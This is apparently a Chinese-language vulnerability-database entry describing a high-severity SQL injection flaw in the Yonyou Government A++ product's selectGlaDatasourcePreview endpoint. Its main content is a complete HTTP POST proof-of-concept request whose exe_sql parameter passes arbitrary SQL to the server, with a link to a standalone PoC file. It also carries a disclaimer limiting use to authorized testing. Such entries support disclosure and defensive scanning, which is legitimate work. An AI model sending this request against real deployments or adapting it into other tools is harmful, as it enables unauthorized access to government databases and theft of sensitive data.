---
title: 用友政务 A++ selectGlaDatasourcePreview SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友政务A++
published: '2023-10-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/03fca0a5-6b5c-4fb6-a524-a3fdfde160fa
biupoc_url: https://poc.biu.life/ti/FjqjXZGE8aXmh1P7FKdK7ajx0-Av3bxh-nMZS-f14qDbM5zkPOhBWQrSYHU2u1I2PjAeaGAaWYq6exEix0Wr2rZFFGsA08C4Ny2A8rTx_GX5YR_l3Kk
references: []
---

# 用友政务 A++ selectGlaDatasourcePreview SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FjqjXZGE8aXmh1P7FKdK7ajx0-Av3bxh-nMZS-f14qDbM5zkPOhBWQrSYHU2u1I2PjAeaGAaWYq6exEix0Wr2rZFFGsA08C4Ny2A8rTx_GX5YR_l3Kk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友政务A++
- **收录日期**：2023-10-16
- **PoC 状态**：Public

## 描述

用友政务 A++ selectGlaDatasourcePreview 接口存在SQL注入漏洞，攻击者利用此漏洞可以获取数据库敏感信息。

## PoC

```http
POST /gla/dataSource/selectGlaDatasourcePreview HTTP/1.1
Host: {{Hostname}}
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 72
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36

exe_sql=SELECT%2011*11&pageNumber=1&pageSize=10&exe_param=11,1,11,1,11,1
```

独立文件：[`pocs/2023/2023_用友政务-a-selectgladatasourcepreview-sql注入漏洞.http`](../../pocs/2023/2023_用友政务-a-selectgladatasourcepreview-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/03fca0a5-6b5c-4fb6-a524-a3fdfde160fa
- 无
